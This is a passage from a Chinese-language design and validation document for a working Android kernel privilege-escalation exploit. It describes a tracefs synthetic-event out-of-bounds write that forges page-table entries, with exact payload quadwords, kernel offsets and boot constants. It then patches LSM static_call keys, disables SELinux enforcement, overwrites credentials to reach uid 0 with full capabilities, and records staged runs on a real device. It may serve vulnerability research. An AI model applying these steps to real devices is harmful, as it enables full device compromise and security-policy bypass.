| PTE[1] | region+0x1000 | `PA_K \| 0x00e8000000000f43` | q1 高 + q2 低 |
| PTE[2] | region+0x2000 | `(PA_K+0x1000) \| flags` | q2 高 + q3 低 |
| … | … | … | … |
| PTE[10] | region+0xa000 | `(PA_K+0x9000) \| flags` = `PA_S \| flags` | q10 高 + q11 低 |
| … | … | … | … |
| PTE[14] | region+0xe000 | `(PA_K+0xd000) \| flags` | q14 高 + q15 低 |
| PTE[15] | region+0xf000 | 0（非存在） | q15 高 32 位 = 0（偏移 120..123），124..127 未写=0 |

- 全部 16 个 qword 非零（q0 低 32 位 `0xffffffff`；q1..q14 低 32 位为 `V[k-1]` 高 32 位 = `0x01600000`/`0x00e80000` 非零；q15 = `0x00e80000` 非零）→ `trace_stack` 扫描 16 个非零 qword，拷贝 128 字节 ✓。
- PTE[0] 写为 `PTE_zero`（与喷射时读缺页的零页 PTE 一致），page 0 保持零页映射；PTE[15]=0 为 `pte_none`，退出时 zap 干净。
- 修复轮（§6.2）用同一打包公式，取 `V[0..14] = PTE_zero`、`V[15]=0`：`q0=0xca142fc3ffffffff`，`q1..q14=0xca142fc301600000`，`q15=0x0000000001600000`。

### 4.3 目标物理地址

- `PA_K = pa_base + 0x2991000`（`__SCK__lsm_static_call_capset_0` link `0xffffffc082991888` → 页内偏移 0x888；capable 槽 0 `0xffffffc082991900` → 0x900）
- `PA_S = pa_base + 0x299a000`（`selinux_state` link `0xffffffc08299a630` → 0x630）
- `PA_Z = pa_base + 0x2942000`（`empty_zero_page` link `0xffffffc082942000`）
- 偏移差：`PA_S - PA_K = 0x9000 = 9 页` ✓（PTE[10] 映射 `PA_K + 9*0x1000`）。

### 4.4 本 boot 具体数值（boot b35a0e94…）

- slide `0x24bf000000`；`pa_base = 0xc7800000`；`_text_virtual = 0xffffffe53f800000`；`kimage_voffset = 0xffffffe478000000`
- `PA_K = 0xca191000`；`PA_S = 0xca19a000`；`PA_Z = 0xca142000`
- `PTE_zero = 0x01600000ca142fc3`
- `PTE[1] = 0x00e80000ca191f43`，`PTE[2] = 0x00e80000ca192f43`，…，`PTE[10] = 0x00e80000ca19af43`，…，`PTE[14] = 0x00e80000ca19ef43`
- 打包后的 input_buf（128 字节 = q0..q15）：
  - `q0 = 0xca142fc3ffffffff`
  - `q1 = 0xca191f4301600000`，`q2 = 0xca192f4300e80000`，`q3 = 0xca193f4300e80000`，…，`q14 = 0xca19ef4300e80000`
  - `q15 = 0x0000000000e80000`
- 修复轮 input_buf：`q0 = 0xca142fc3ffffffff`，`q1..q14 = 0xca142fc301600000`，`q15 = 0x0000000001600000`
- 7 个槽运行时值（`0xffffffe53f227b6c / 0xffffffe53f24e554 / 0xffffffe53f0b4964 / 0xffffffe53f24d94c / 0xffffffe53f31c5e4 / 0xffffffe53f934150 / 0xffffffe53f6993b0`）

---

## 5. 提权（纯数据面，无代码执行、无函数指针注入到可调用路径之外的代码）

### 5.1 LSM `static_call` key 页（页 1 = VA `region+0x1000`）

设备无 `CONFIG_HAVE_STATIC_CALL`（generic 实现）：`static_call(name)(...)` 展开为 `((typeof(STATIC_CALL_TRAMP(name))*)(STATIC_CALL_KEY(name).func))(...)`，运行时读 key 的 8 字节 `func`。

`struct static_call_key` BTF size=8（仅 `func`）；每个槽布局 = `[func 8B][static_key 16B]`，步长 0x18；`static_key.enabled` 在 key+8（u32）：

| 槽 | capable key 偏移 | 原值（link） | capset key 偏移 | 原值（link） | active |
|---|---|---|---|---|---|
| 0 | 0x900 | cap_capable `0xffffffc080227b6c` | 0x888 | cap_capset `0xffffffc08031c5e4` | 1 |
| 1 | 0x918 | safesetid_security_capable `0xffffffc08024e554` | 0x8a0 | selinux_capset `0xffffffc080934150` | 1 |
| 2 | 0x930 | selinux_capable `0xffffffc0800b4964` | 0x8b8 | bpf_lsm_capset `0xffffffc0806993b0` | 1 |
| 3 | 0x948 | bpf_lsm_capable `0xffffffc08024d94c` | 0x8d0 | NULL | 0 |
| 4 | 0x960 | NULL | 0x8e8 | NULL | 0 |

（active 静态键 `security_hook_active_*` 在 key+8，`static_branch_unlikely` 由 boot 时 `static_branch_enable` 打补丁；槽 4 的分支被跳过。）

**改写**（先读原值保存，再写）：
- `capable_0 = capable_1 = capable_2 = capable_3`（`bpf_lsm_capable`）
- `capset_0 = capset_1 = capset_2`（`bpf_lsm_capset`）
- 写前校验：`capable_3`/`capset_2` 非零且满足 §3.4 的 slide 一致性；active 键值 `*(u32*)(key+8)` 为 1（capable 0..3、capset 0..2）。
- **kCFI 论证**：`bpf_lsm_capable/capset` 由 `LSM_HOOK` 宏以与 `cap_capable`、`selinux_capable` 完全相同的原型生成（`include/linux/lsm_hook_defs.h`），`noinline int … { return 0; }`；`__CALL_STATIC_INT` 的间接调用点类型哈希相同 → 过 CFI；函数有 BTI 着陆垫 → 过 BTI。
- `call_int_hook` 语义：`R = static_call(...)(); if (R != LSM_RET_DEFAULT(HOOK)) goto OUT;`；DEFAULT=0 → 所有槽返回 0 → `security_capable/security_capset` 返回 0。

### 5.2 `selinux_state.enforcing`（页 10 = VA `region+0xa000`，偏移 0x630）

- BTF：`selinux_state` size=112，`enforcing@0`（bool）、`initialized@1`。写 1 字节 `0`（先保存原值）。
- 置 0 后 SELinux permissive：后续 root 动作（如 insmod/late-load）的 AVC 只审计不拒绝。

### 5.3 `capset()` + `setresuid(0,0,0)`

- `SYSCALL_DEFINE2(capset)`：`cap_validate_magic` → 读 header/data → `security_capset(new, old, &effective, &inheritable, &permitted)` → 返回 0（已 patch）→ `commit_creds(new)`；无其它 capability 检查。
  - 传 `_LINUX_CAPABILITY_VERSION_3`，`effective = permitted = inheritable = 0x1ffffffffff`（CAP_LAST_CAP=40）。
- `__sys_setresuid(0,0,0)`：
  - uid 变化 → `ns_capable_setid(old->user_ns, CAP_SETUID)` → `ns_capable_common(..., CAP_OPT_INSETID)` → `security_capable(current_cred(), ns, CAP_SETUID, opts)` → 0（已 patch）→ 通过；
  - `security_task_fix_setuid(new, old, LSM_SETID_RE)`：
    - `cap_task_fix_setuid` → `cap_emulate_setxuid`：old euid=2000 → new euid=0 → `new->cap_effective = new->cap_permitted`（保持全 caps）✓；
    - `safesetid_task_fix_setuid`：`setid_policy_lookup(uid=2000)` → 无策略（当前策略仅 `10401:10401`）→ `SIDPOL_DEFAULT` → 返回 0 ✓；
    - SELinux 无 `task_fix_setuid` 钩子（hooks.c 仅注释）✓；
  - `commit_creds` → uid/euid/suid/fsuid=0，CapEff=CapPrm=CapInh=0x1ffffffffff，`cred->user_ns=init_user_ns`。
- 验证：`getuid()==0`；读 `/proc/self/status` 的 `CapEff`；`setenforce` 路径（写 `/sys/fs/selinux/enforce` 需 `capable(CAP_MAC_ADMIN)`，已 patch → 可写，作为备用）。

### 5.4 后续 root 动作

- 本设计只到「uid 0 + 全 caps + permissive」；后续 root 动作（挂载、加载模块等）不在本仓库范围，且须在恢复 `enforcing=1` 之前完成。

### 5.5 备选目标（不采用，备查）

- 直接改当前 `cred`（需 cred 地址：perf 0211 泄 `current`/`pt_regs`，或 99163 读 `init_task` 链表）——写入次数更少但需额外泄漏；本设计的 static_call 方案不需要 cred 地址且恢复简单。

---

## 6. 清理与复原（顺序强制）

### 6.1 恢复静态调用与 SELinux

- **立即**（提权验证后、修复轮之前）：通过页 1 写回 5 个原 func 指针（capable 0/1/2、capset 0/1）；此后能力检查回到真实 cred（已是全 caps）→ 校验读回 7 个槽值与 §4.4 一致。
- 页 10 的 `selinux_state.enforcing` 在 root 动作（需要 permissive）完成后写回 `1`；若无需 permissive 动作可立即写回。

### 6.2 PTE 修复轮（**必须**，否则退出即崩）

- 原因：我们的 PTE 指向内核镜像页（PageReserved）。`vm_normal_page()`（6.18）对非 special、`pfn_valid` 的 PTE 直接 `return pfn_to_page(pfn)`（**不因 PageReserved 返回 NULL**）；`exit_mmap`/`munmap` 会 `folio_remove_rmap_ptes` + `put_page` 到保留页 → mapcount/refcount 下溢 → `BAD_PAGE`/panic（`panic_on_oops=1`）。
- 修复方法：对同一 CPU、同一环页再做一次对齐 OOB（复位 → 填充 4056 → 触发），`input_buf` 换成修复打包（`V[0..14] = PTE_zero`、`V[15]=0` → `q0=0xca142fc3ffffffff`，`q1..q14=0xca142fc301600000`，`q15=0x0000000001600000`；由 pa_base 计算）；`v = input_buf - S_next` 按 §2.6 重测。
  - 命中在页1（P）时：复位后首页即 P，直接 34×116 + 112 → 4056；
  - 命中在页2（B）时：复位后先写 34×116（3944）+ 1×136（cnt=110 → ALIGN(110+26,4)=136）恰好 4080 填满 P，再写 35 个 marker（第 1 个 116 触发 `rb_move_tail` 落到 B 的 w=0..116，随后 33×116 + 1×112）→ B w=4056。
- 修复后验证：先对命中区间做 TLB 刷新——`mprotect(region, 2MB, PROT_NONE)`（`pte_modify` 清 `PTE_VALID` 置 `PTE_PRESENT_INVALID`，`pte_needs_flush` 为真 → 范围 TLB 刷新）再 `mprotect(region, 2MB, PROT_READ)`（恢复 `PTE_zero` 值，再次刷新）；随后读 `*(u64*)(region+0x1000) == 0` 与 `*(u64*)(region+0x0000) == 0`（零页映射可读，返回 0）。不得再写 `region+0x1000..0xe000`（只读零页，写会触发正常 COW）。
- 修复轮同样做 stats 双检查（填充后 `entries=35, bytes=4056`（P 轮）/`71, 8132`（B 轮）；触发后 `36, 4076` / `72, 8152`）；若修复轮可疑，重复修复轮直至通过。
- 修复完成后进程可安全 `exit`：zap 见 PTE[0..14] 为 special+零页 PTE（`vm_normal_page` 返回 NULL，静默清 PTE，无 rmap/put_page），PTE[15] = 0（`pte_none`）；PTE 页随 mm 释放。
  - 若命中轮因中断出现 `TIME_EXTEND` 可疑偏移（§1.4），PTE[0..15] 可能被写成 q0..q15 的错位组合；修复轮按对齐布局覆盖 PTE[0..14]，且 PTE[15] 高 32 位（偏移 124..127）在可疑轮与修复轮均为 0 → 最终 PTE[15]=0；修复轮之前**不得触碰**该区域任何页。

### 6.3 tracefs 复原

1. `tracing_on=0`；
2. 删除攻击 hist 与测量 hist（`!<原串>`）；删除 `enable_event:synthetic:cc769`；删除所有 `disable_event:*`；
3. `echo "!cc769" >> synthetic_events`；确认 `synthetic_events` 为空；
4. root：把原 `set_event` 列表（15 个事件）写回 `set_event`（撤销 disable_event 造成的注销）；把 `buffer_size_kb` 写回 `16387`（恢复 4113 页/CPU）；`echo > error_log` 截断；确认 `options/overwrite=1`、`tracing_on=0`；
5. 用 root 核对 `events/kmem/rss_stat/enable==0`、无残留 trigger。

### 6.4 退出

- 关闭 uhid fd（`uhid_char_release` 释放 9232 对象）；munmap 48GB（16384 个 PTE 页回收）；进程退出。
- 若 root 动作是 exec 新程序：exec 前必须已完成修复轮（exec 会拆旧 mm）。

---

## 7. 安全边界与风险矩阵

### 7.1 红线对照

| 红线 | 本设计 |
|---|---|
| 不装/不用 QEMU | 不涉及（仅真机受控 + 离线静态） |
| 97934/97936（hist `keys=STACKTRACE`/`.stacktrace`） | 不使用；hist 仅 `keys=common_pid`/`keys=size.hex`，栈字段在合成事件侧（769c） |
| 74391（字段名 L≥229） | 不涉及（合成字段名 `st`） |
| 89746 规则 | 不涉及 |
| `synthetic_events` 只用 `>>` | 是 |
| 不触发 panic 路径 | 跨页写前有 stats 检查；命中即停；不读被破坏的 trace |
| 不重启设备 | 是 |
| 探针后清理 trigger/临时合成事件、root 截断 error_log | 是（§6.3） |

### 7.2 风险矩阵

| 风险 | 概率/影响 | 缓解 |
|---|---|---|
| 跨页写落到非 PTE 内核页 | 低 / 高（panic） | 缩容后同 CPU 喷射；安静 CPU 6；miss 前先确认 stats；可先做 root 校准（§8 Stage 3）；命中即停 |
| 背景事件插入致偏移 | 低 / 中（填充期间的干扰被填充后 stats 检查拦截；采样后到触发前的干扰使事件移到下一页 w=0、拷贝页内；仅中断致 `TIME_EXTEND` 会错位到下一页偏移 0，被触发后 stats 检查判为可疑并修复） | 绑 CPU6；disable_event 静默；`entries/bytes` 双检；可疑即先修复轮 |
| 进程在修复前死亡 | 低 / 高（exit_mmap zap 保留页） | 命中后立即提权并修复；期间不 fork/exec/munmap；不安装会杀进程的路径 |
| pa_base 假设错 | 低 / 中（读到错误 RAM 页 → 签名不过，无写） | 用 99163 读 `kimage_voffset` 实算；签名 7 指针一致性校验 |
| 修复轮失败/遗漏 | 低 / 高 | 修复后读回 `*(u64*)(region+0x1000)==0` 校验；未通过不得 exit |
| 内存/VA 限额 | 低 | 16384 region：PTE 64MB + 零页映射；overcommit=1；VA 32GB |
| 不测 crash 后状态 | — | 若发生 panic 设备重启，KASLR 变化；本设计所有数值运行时重新泄漏 |

---

## 8. 分阶段验证（已完成）

**Stage 0（已完成）**：静态核对（`docs/STATIC_CHECK.zh.md`）：设备代码存在漏洞、fix 不在 ksyms、Shell 可达性成立。

**Stage 1（安全，页内回绕，无跨页）—— 2026-12-29 真机执行，全部通过（`fail_count=0`）**：
- 工具：`tools/probe769c.c`（aarch64-linux-android-clang 编译，Shell uid 2000 运行），日志 `evidence/stage1_769c_final_run1.log`；
- 流程：开 `/dev/uhid` + kmalloc raw 取地址 → 建 `cc769 long[] st` + `enable_event` + 预热 → 测量 hist 得 `S_m` → 攻击 hist `v=size+0xCONST` + `onmatch(kmem.rss_stat).cc769($v)` + 过滤 `size==S_next` → 写 uhid 载荷（128B）→ 复位 → `tracing_on=1` → 填充 `T=2000`（17×116 + 1×28；18 个事件）→ 写缺页触发 → `tracing_on=0` → 统计/直方图校验 → 再写 1 个 marker 验证 writer 只前进 20 → 读 `trace` → 清理；
- 实测：`S_m=0xb5000` → `S_next=0xb6000`，`CONST=0xffffff88ff30e048`；填充后 `entries=18, bytes=2000`；触发后 `entries=19, bytes=2020`（合成事件长度恰为 20）；攻击 hist 出现本 PID 条目；再写 marker 后 `entries=20, bytes=2136`（+116，证明合成事件后 w=2020）；`trace` 文本出现 `cc769: st=STACK:`；
- 原始页核对（`trace_pipe_raw`）：合成事件在 raw 2016（ring 2000），`fields[0]` = `offset=16, len=128`（`10 00 80 00`）；`vardump` 模式确认 hist var 值恰为 `input_buf`（`ccd: val=-546819030968 = 0xffffff80af0bc048`）；
- 设备状态：boot_id 不变、enforce=1、kmalloc/kfree/kmem_cache_alloc/rss_stat enable 均 0、`rss_stat/trigger` 仅剩表头、`synthetic_events` 空、`error_log` 已由 root 截断为 0、dmesg 无 BUG/oops/WARNING。
- **执行中发现的设备细节（已纳入设计）**：
  1. 设备 tracefs 遗留过滤器：`kmem/kmalloc/filter = comm == "bpfprobe"`、`kmem/kfree/filter = comm ~ "kworker*"`、`kmem/kmem_cache_alloc/filter = comm == "allocprobe"`（此前研究工具所设；kmalloc/filter 为 0640 + debugfs_tracing_debug，Shell 不可写）。Shell 解法：进程内 `prctl(PR_SET_NAME, "bpfprobe")` 匹配之，不改 tracefs 状态；通用设备若无 filter 则直接可用（或 root 清空 filter）。
  2. `trace_pipe_raw` 返回的页数据含 16 字节 `buffer_data_page` 头（`time_stamp@0`、`commit@8`），事件从偏移 16 开始；`ring_buffer_read_page` 只拷贝 `commit` 字节，**commit 之后的越界写字节在 raw 读中显示为 0**（Stage 1 的 copy 在 ring 2020..2147、commit=2020，故 raw dump 该区为 0 属正常，不是没写）。
  3. `trace` 文本打印 stack 字段时，`print_trace_lat_context` 会把 `iter->ent` 拷入 `iter->temp`（仅 `ent_size` 字节），`print_synth_event` 再按 `offset=16,len=128` 从 `iter->temp+16` 读——读到的是 temp 缓冲残留（前一个 marker 的 'A'），**不能用于判断越界写内容**；验证以 stats（事件长度 20/28）、`fields[0]={16,128}`、var 值=`input_buf`、扫描 16 个非零 qword 为准。
  4. 进程栈页缺页会导致 `size` 在测量与触发之间多 +0x1000（`S_m` 与触发不符、hist 不匹配）→ 必须预触栈（`touch_stack(16)`，64KB）且 hist 解析缓冲改 static；工具另加最多 3 次「重新测量→重新装 hist→触发」重试（不匹配时 stats 停在 18/2000，无任何越界，安全重试）。
  5. `rss_stat` 的 size 实测约 `0xb5000`（~740KB，含进程栈/堆/pool 等匿名页）。

**Stage 2（只读环境核对，root 可用时）**：`/proc/iomem`（pa_base）、`/sys/kernel/security/safesetid/uid_allowlist_policy`（确认无 2000 策略）、memcg `memory.max`、`set_event` 列表、`buffer_size_kb` 原值；确认 `vm.overcommit_memory=1`、THP=never。

**Stage 3（root 辅助校准，只读）**：`tools/calib769c2.c` 读取 8 个 CPU 环缓冲页的 list 顺序、物理邻页内容，核对保留页 P/B/Q 与 reader 页的邻居是否为本进程的零页 PTE；日志 `evidence/stage3_769c_a4096_4.log`。实测确认：grow 到 3 页后 `P->next = Q`（N1）→ 触发写落在 `Q`（或 `P`）的物理下一页；`N1` 的邻居 q0=`0x1600000ca142fc3` 即本进程 PTE 页。

**Stage 4a（安全几何验证，不触发越界）**：`tools/stage4a_769c.c` 只做 shrink → spray → grow → 找命中页 → 填充 `T=4056` → stats 检查（35/4056 → 36/4076），不写越界载荷；日志 `evidence/stage4a_A4080.log`（`fail_count=0`）。

**Stage 4/5（跨页写、提权、修复、清理）**：`tools/lpe769c.c`（v11）一次运行完成：OOB round1（15 PTE 载荷）→ 扫描定位 region → 清 syslog 槽 → keys/enforcing → capset + setresuid(0) → 恢复 keys → 任务链表反查 cred → pre-round2 TLB flush → OOB round2（映射 cred 物理页）→ 写 cred 全 caps + gid=0 → 修复轮（PTE_zero）→ 99163 回读确认 → mprotect/读回 0 → 清理。两次成功运行见 `docs/VALIDATION.zh.md`。

---

## 9. 变体：App 域 / 开窗

- **App Enforcing**：tracefs 被 SELinux 拒绝（`untrusted_app` 无 tracefs 访问），不可达。
- **App + 53362 开窗（permissive）**：可达，差异：
  - 受控缓冲：`/dev/uhid` 0660 root:uhid 被 DAC 挡 → 改用 BPF `ARRAY` map `value_size=1024`（`map->value = map + 0x140`，kmalloc-cg-2k），`BPF_MAP_UPDATE_ELEM` 更新；
  - 地址泄漏：72402 verifier 日志（App+窗可达）给 `map` 基址与 `map->value`；
  - slide：99163 读 `map->ops`（`struct bpf_map.ops@0` → `array_map_ops`，link 从 ksyms 取）→ slide；再读 `kimage_voffset` → pa_base；
  - 测量：`hist` 文件 0440 root:readtracefs 对 App 不可读 → 改用 `trace`（0666）：临时 `echo 1 > rss_stat/enable`（0666），写缺页，读 trace 文本 `rss_stat: … size=<dec>B`，`echo 0 > enable`，复位；
  - 背景事件静默：`disable_event` 触发器同样适用（rss_stat trigger 0666）；
  - 其余（PTE 喷射、载荷、提权、修复）与 Shell 相同。
- **Shell + 开窗**：与 Shell 相同（无新增）。

---

## 10. 未决问题与待验证假设

1. `list` 细节：`rb_remove_pages` 后 `cpu_buffer->pages = next_page`（P）且 `P->next = B`，复位后首页=P；Stage 3 校准可直接确认 list 顺序与物理邻接方向。
2. 缩容释放页被 PTE 喷射回收的实际比例（同 CPU PCP 局部性）——Stage 3 量化。
3. `stats` 的 `bytes` 是否含未提交事件（本设计在 tracing_on=0 后读，均为已提交）；Stage 1 已验 `18/2000 → 19/2020`。
4. 合成事件 `long[]` 字段经 hist var `$v` 传参在设备上的实际接受情况：Stage 1 已验（接受，v=input_buf，fields[0]={16,128}）。
5. 设备是否有 `S1PIE`（ID_AA64MMFR3_EL1.S1PIE）：两种解释下 PTE 0x00e8…0f43 均 EL0 RW（§4.1）。
6. `kimage_voffset` 低 24 位是否为 0（取决于 pa_base/slide 的 2MB 对齐）；按字节读 8 次兜底。
7. 大尺寸 mmap（48GB）在 Shell cgroup 的 memcg 限额（PTE 页 `__GFP_ACCOUNT` 记账）：Stage 2 核对 `memory.max`，必要时降到 16384 region（32GB）。
8. 可选：disable_event 静默后 sde 事件被 SOFT_DISABLED，收尾用 root 写 `set_event` 恢复原 15 个事件。

---

## 11. 关键常量速查（boot b35a0e94；新 boot 589f8b9b 仅 slide 变，PA_* 不变）

```
boot_id            b35a0e94-70a5-4cdd-b250-c0ef139483a3
slide              0x24bf000000
pa_base            0xc7800000
_text_virtual      0xffffffe53f800000
kimage_voffset     0xffffffe478000000   (link 0xffffffc081a77008)
uhid_device_add_worker link 0xffffffc080f811ec  (runtime 0xffffffe53ff811ec)
keys page   PA_K   0xca191000   (PA = pa_base + 0x2991000)
selinux pg  PA_S   0xca19a000   (PA = pa_base + 0x299a000)
zero page   PA_Z   0xca142000   (PA = pa_base + 0x2942000)
PTE flags (RW)     0x00e8000000000f43
PTE_zero           0x01600000ca142fc3
T (event start)    4056 (ring index) = 物理 4072..4091；copy 起点物理 4092
                   → 本页尾 4092..4095 (q0 低32) + 下一页 0..123 (PTE[0..14] + PTE[15]低32=0)
padding            34 × write(94B) + 1 × write(88B) = 34×116 + 112 = 4056
stats 期望         P: 35/4056 → 36/4076；B(页2): 71/8132 → 72/8152
packed hit payload q0=0xca142fc3ffffffff; q1=0xca191f4301600000; q2..q14=0xca19{2..e}f4300e80000;
                   q15=0x0000000000e80000
packed repair      q0=0xca142fc3ffffffff; q1..q14=0xca142fc301600000; q15=0x0000000001600000
capable keys       [0x900,0x918,0x930,0x948,0x960]  (slot+8 = active key)
capset  keys       [0x888,0x8a0,0x8b8,0x8d0,0x8e8]
selinux_state.enforcing @ page offset 0x630 (byte 1→0)
cap set            effective=permitted=inheritable=0x1ffffffffff
```

（注：`q2..q14 = 0xca19{2..e}f43_00e80000` 指 q2=0xca192f4300e80000，q3=0xca193f4300e80000，…，q14=0xca19ef4300e80000。）

---

## 附一：2026-12-29 19:03:33 设备 panic 事故与修复（详见 `docs/INCIDENT.zh.md`）

- **现象**：boot `b35a0e94` 在 19:03:33 内核 oops → panic → 重启。崩溃点 `__umount_mnt+0x78`（`hlist_del_init_rcu(&mnt->mnt_hash)`），`mnt->mnt_hash.next = 0x0000001000000b1b`（非法地址）；触发进程为一个应用进程（UID 10127，PID 20347）在致命信号退出时拆除私有 mount namespace（`put_mnt_ns → umount_tree → umount_mnt → __umount_mnt`）。崩溃前 28s（19:03:05）有 2 个空 tombstone。
- **与本轮工具的关系**：工具写入仅涉及本进程 PTE 页、static_call keys 页、`selinux_state.enforcing`、本进程 cred；坏值与任何载荷值不符，mount 结构不在映射范围。最后一次运行 `lpe769c4_r3976` 日志在 panic 中丢失（1697B 全 NUL），不能完全排除"邻页实为其它进程 PTE 页"的假阳性风险（该风险也解释不了 mount 坏值）。
- **验证轮已完成项**：v3（`lpe769c3_r3984`）全链成功：round1 OOB → 扫描定位 region（c=3 idx=3469）→ syslog_2..4 槽清零恢复 → keys 校验 → patch capable/capset + enforcing=0 → capset + setresuid(0,0,0) → uid=0 → 恢复 keys → 任务链表反查 task→cred → round2（PTE[2] 映射 cred 页）→ cred 写入 cap_effective/permitted/inheritable/bset=0x1ffffffffff、gid=0 → 回读 CapEff=0x1ffffffffff → repair 轮 → mprotect(PROT_NONE→PROT_READ) → 读回 0 → 清理，`fail_count=0`。
  - 发现：`cap_capset` 被替换为 `bpf_lsm_capset` 时 capset 不写 cred（真实 `cap_capset` 有子集检查无法提权），故全 caps 需直接写 cred（任务链表 → task->cred → 映射 cred 物理页）。
  - 发现：round2 若复用已访问的 PTE[1] 会因 stale TLB 写错页（v2 事故，已改 PTE[2]）。
- **修复**：①喷射时每个 region 读缺页 page0+page1，OOB 前校验 `PTE[0]==PTE[1]==PTE_zero` 且 2/3/15/64/511 为 0；②precheck 自适应实际 `buffer_size_kb` 并校验 `orig_pages >= spray_n+64`；③repair 轮后用 99163 回读邻页确认恢复为 `PTE_zero/PTE_zero`。
- **重启后设备**：新 boot `589f8b9b`，enforce=1，packages 正常（611），tracefs 为 boot 默认（buffer_size_kb=1410、厂商 synthetic 事件 2 个、set_event 18 项），无本工具残留。

---

## 附二：新 boot（589f8b9b）验证轮与 stale TLB 修复（2026-12-29 晚，详见 `docs/VALIDATION.zh.md`）

- 新 boot slide `0x1b65200000`（146299 oracle 4.4ms）、pa_base 仍 `0xc7800000`；PA_K/PA_S/PA_Z 不变。
- 工具 v5→v10 在新 boot 上跑通到 round2：双 PTE_zero 签名命中（spray_b=8 命中率约 25%）、round1 精确 106/12236、region 找到、slots/keys/uid=0/恢复/enforcing=1 全 PASS、task pid 匹配、cred 指针经 99163 校验正确、round2 精确 106/12236；但 cred 用户态读始终命中 round1 旧映射（v8 PTE[2]→PA_K+0x1000、v10 PTE[3]→PA_K+0x2000 内容逐字节吻合）→ 判定为 CPU TLB 对同 64B PTE line 的预取残留（stale TLB）。
- 期间修复：①`tracing_stats_read` 在 tracing_on=1 时 kfree（28B kmem:kfree，call_site `tracing_stats_read+0x284`）顶走 synth 事件 → stats 改在 tracing_on=0 读；②cred sanity 读后 read hist 残留 → do_round 强制 ccs_hist_remove；③ambiguous 触发必须走 repair+99163 回读确认。
- v11 修复：pre-round2 对 region 做 `mprotect(PROT_NONE)→mprotect(PROT_READ|WRITE)` 刷 TLB；静态核对 `change_pte_range` 对 round1 的 PA_K 映射（非 special、内核镜像页）只做 pte_modify+flush（folio_test_anon=false → set_write=false，无 rmap/refcount/put_page），零页 special PTE 保留 SPECIAL；flush 后 round2 写入 PTE[3]=cred 页（DBM/RW），首次访问走新 PTE。
- **验证结果**：v11 连续两次全链通过（`evidence/lpe_v11b_r3968.log` target_idx=0、`evidence/lpe_v11c_r3984.log` target_idx=2），`pre_round2_tlb_flush` PASS → `cred before: uid=0 euid=0` → 写后 `CapEff/CapPrm/CapInh/CapBnd=0x1ffffffffff`、`uid=0 gid=0` → repair 邻页 `PTE_zero×2` → phase9 读回 0 → cleanup，`fail_count=0`。
